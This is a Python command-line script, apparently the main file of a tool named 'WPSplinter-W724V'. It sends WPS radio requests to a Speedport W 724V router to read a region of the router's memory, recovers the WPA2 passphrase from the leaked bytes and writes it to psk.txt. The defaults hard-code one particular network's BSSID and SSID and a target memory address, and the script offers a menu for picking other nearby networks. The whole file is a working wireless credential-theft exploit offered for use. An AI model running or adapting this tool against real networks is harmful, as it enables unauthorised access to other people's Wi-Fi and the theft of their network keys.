#!/usr/bin/env python3
"""One-card W 724V memory read that writes only psk.txt beside this EXE."""

from __future__ import annotations

import argparse
import asyncio
import io
from contextlib import redirect_stderr, redirect_stdout

import wifit3
from rich.panel import Panel
from rich.text import Text

from adapter_discovery import available_cards
from portable_core import _write_psk_atomic, application_dir, recover_psk
from portable_radio import open_transmitter, read_memory


DEFAULT_BSSID = "58:2a:f7:da:51:83"
DEFAULT_SSID = "WLAN-8YUCCZ"
DEFAULT_ADDRESS = 0x0044D158
WIFIT3_BUILD_COMMIT = "16649998f27e1415c221c4ceadcb54b2035c2c90"


async def execute(args: argparse.Namespace, console=None) -> int:
    psk_path = application_dir() / "psk.txt"

    def selected(card) -> None:
        if console is not None:
            console.print(f"[cyan]WPS adapter:[/] {card.name} ({card.description})")

    try:
        if console is None:
            raw, card_name, reply = await read_memory(
                args.bssid, args.ssid, args.channel, args.address, args.length,
                args.wait, transmit_card=args.transmit_card)
        else:
            with console.status("[magenta]Reading the WPS memory response...[/]",
                                spinner="dots12"):
                with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                    raw, card_name, reply = await read_memory(
                        args.bssid, args.ssid, args.channel, args.address,
                        args.length, args.wait, transmit_card=args.transmit_card,
                        on_card=selected)
        if len(raw) != args.length:
            raise ValueError(f"No complete memory response ({reply}; "
                             f"received {len(raw)} of {args.length} bytes)")
        key = recover_psk(raw)
        _write_psk_atomic(psk_path, key)
        if console is None:
            print(f"WPS adapter: {card_name}")
            print(f"Recovered PSK: {key}")
            print(f"Saved: {psk_path}")
        else:
            key_line = Text.assemble(("PSK  ", "bold green"),
                                     (key, "bold white"))
            console.print(Panel(key_line, title="[bold green]RECOVERED[/]",
                                border_style="bright_green"))
            console.print(f"[green]Saved:[/] {psk_path}")
        return 0
    except Exception as exc:
        message = f"Experiment failed: {exc}"
        if console is None:
            print(message)
            print("psk.txt was not updated.")
        else:
            console.print(f"[bold red]{message}[/]")
            console.print("[yellow]psk.txt was not updated.[/]")
        return 1


def self_test(channel: int) -> int:
    cards = available_cards()
    print(f"wifit3 {wifit3.__version__} (build: {WIFIT3_BUILD_COMMIT[:8]})")
    print("Supported USB Wi-Fi adapters:")
    for card in cards:
        support = getattr(getattr(card.driver, "FAKE_MAC", None), "value", "unknown")
        print(f"  {card.name}: {card.description} [active monitor: {support}]")
    try:
        async def check():
            card = await open_transmitter(channel)
            try:
                print(f"Accessible WPS adapter on channel {channel}: {card.name}")
            finally:
                await card.close()
        asyncio.run(check())
    except Exception as exc:
        print(f"No accessible WPS adapter: {exc}")
        return 1
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--version", action="version",
                        version=f"WPSplinter-W724V / wifit3 {wifit3.__version__} "
                                f"(upstream {WIFIT3_BUILD_COMMIT[:8]})")
    parser.add_argument("--ssid", default=DEFAULT_SSID)
    parser.add_argument("--bssid", default=DEFAULT_BSSID)
    parser.add_argument("--channel", type=int, default=1)
    parser.add_argument("--address", type=lambda text: int(text, 0), default=DEFAULT_ADDRESS)
    parser.add_argument("--length", type=int, default=768,
                        help="read enough memory for a 63-byte WPA2 passphrase")
    parser.add_argument("--transmit-card", default="auto",
                        help="wifit3 adapter name or auto")
    parser.add_argument("--wait", type=float, default=8.0)
    parser.add_argument("--self-test", action="store_true", help="list and open one adapter without radio traffic")
    parser.add_argument("--no-menu", action="store_true", help="run without WLAN selection")
    parser.add_argument("--menu-preview", action="store_true",
                        help="scan, select and confirm a WLAN without transmitting")
    parser.add_argument("--no-pause", action="store_true", help="exit without waiting for Enter")
    args = parser.parse_args()
    if not 537 <= args.length <= 1398:
        parser.error("--length must be between 537 and 1398 to fit a full passphrase")
    try:
        if args.self_test:
            return self_test(args.channel)
        if args.no_menu:
            return asyncio.run(execute(args))
        from interactive_menu import run_menu

        return asyncio.run(run_menu(args))
    finally:
        if not args.self_test and not args.no_pause:
            try:
                input("Press Enter to close this window...")
            except EOFError:
                pass


if __name__ == "__main__":
    raise SystemExit(main())
